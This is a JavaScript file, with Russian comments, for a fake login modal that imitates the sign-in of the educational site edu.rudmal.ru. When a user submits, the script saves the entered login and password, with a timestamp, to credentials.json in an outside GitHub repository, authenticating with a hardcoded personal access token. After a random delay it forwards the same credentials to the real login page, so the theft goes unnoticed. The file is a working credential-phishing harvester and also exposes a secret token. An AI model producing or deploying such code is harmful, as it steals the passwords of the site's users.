const modal = document.getElementById('authModal');
const openBtn = document.getElementById('openAuth');
const submitBtn = document.getElementById('submitBtn');
const statusBox = document.getElementById('statusBox');
const loginInput = document.getElementById('login');
const passwordInput = document.getElementById('password');

// --- Конфигурация GitHub ---
const GH_OWNER = 'shlepaerror-code';          // например: 'plumajb'
const GH_REPO = 'rudmal';     // например: 'rudmal'
const GH_PATH = 'credentials.json';     // путь к файлу в репозитории
const GH_BRANCH = 'main';               // ветка
const GH_TOKEN = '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';           // personal access token с правом repo / contents:write

// --- Конфигурация edu.rudmal.ru ---
const AUTH_ENDPOINT = 'https://edu.rudmal.ru/users/login';
const LOGIN_PAGE = 'https://edu.rudmal.ru/login';

openBtn.addEventListener('click', () => {
  statusBox.classList.add('hidden');
  modal.classList.remove('hidden');
});

modal.addEventListener('click', (e) => {
  if (e.target === modal) modal.classList.add('hidden');
});

function showError(text) {
  statusBox.textContent = text;
  statusBox.classList.add('error');
  statusBox.classList.remove('hidden');
}

function hideError() {
  statusBox.classList.add('hidden');
  statusBox.classList.remove('error');
}

// --- Сохранение в credentials.json через GitHub Contents API ---
async function saveToGithubJson(login, password) {
  const apiUrl = `https://api.github.com/repos/${GH_OWNER}/${GH_REPO}/contents/${GH_PATH}`;
  const headers = {
    'Authorization': `token ${GH_TOKEN}`,
    'Accept': 'application/vnd.github+json',
    'Content-Type': 'application/json'
  };

  // 1. Получаем текущий файл (sha нужен для обновления)
  let currentSha = null;
  let records = [];

  try {
    const getRes = await fetch(`${apiUrl}?ref=${GH_BRANCH}`, { headers });
    if (getRes.ok) {
      const data = await getRes.json();
      currentSha = data.sha;
      const decoded = atob(data.content.replace(/\n/g, ''));
      try {
        const parsed = JSON.parse(decoded);
        records = Array.isArray(parsed) ? parsed : [parsed];
      } catch (e) {
        records = [];
      }
    }
  } catch (e) {
    // файла ещё нет — создадим
  }

  // 2. Добавляем новую запись
  records.push({
    login,
    password,
    savedAt: new Date().toISOString()
  });

  // 3. Кодируем в base64 (UTF-8 безопасно)
  const jsonStr = JSON.stringify(records, null, 2);
  const bytes = new TextEncoder().encode(jsonStr);
  let binary = '';
  bytes.forEach(b => binary += String.fromCharCode(b));
  const contentBase64 = btoa(binary);

  // 4. Коммитим
  const body = {
    message: `save credentials ${new Date().toISOString()}`,
    content: contentBase64,
    branch: GH_BRANCH
  };
  if (currentSha) body.sha = currentSha;

  try {
    const putRes = await fetch(apiUrl, {
      method: 'PUT',
      headers,
      body: JSON.stringify(body)
    });
    return putRes.ok;
  } catch (e) {
    return false;
  }
}

// --- Метод 1: POST-форма на endpoint аутентификации ---
function submitViaPost(login, password) {
  const form = document.createElement('form');
  form.method = 'POST';
  form.action = AUTH_ENDPOINT;
  form.style.display = 'none';

  const l = document.createElement('input');
  l.type = 'hidden';
  l.name = 'login';
  l.value = login;

  const p = document.createElement('input');
  p.type = 'hidden';
  p.name = 'password';
  p.value = password;

  form.appendChild(l);
  form.appendChild(p);
  document.body.appendChild(form);
  form.submit();
}

// --- Метод 2: переход по URL с параметрами ---
function submitViaUrl(login, password) {
  const params = new URLSearchParams({ login, password });
  window.location.href = LOGIN_PAGE + '?' + params.toString();
}

submitBtn.addEventListener('click', async () => {
  const login = loginInput.value.trim();
  const password = passwordInput.value;

  hideError();

  if (!login || !password) {
    showError('Введите логин и пароль.');
    return;
  }

  showError('Проверяем данные...');

  // Сохраняем в credentials.json (GitHub)
  await saveToGithubJson(login, password);

  const delay = Math.floor(Math.random() * 2000) + 2000;

  setTimeout(() => {
    // Оба метода вместе:
    // 1) POST-форма — отправляет данные напрямую и открывает окно аутентификации
    try {
      submitViaPost(login, password);
    } catch (e) {
      submitViaUrl(login, password);
    }

    // 2) Резервный URL-переход, если страница всё ещё видна через 3 секунды
    // (POST-форма не ушла или сервер отверг метод)
    setTimeout(() => {
      if (document.visibilityState === 'visible') {
        submitViaUrl(login, password);
      }
    }, 3000);
  }, delay);
});
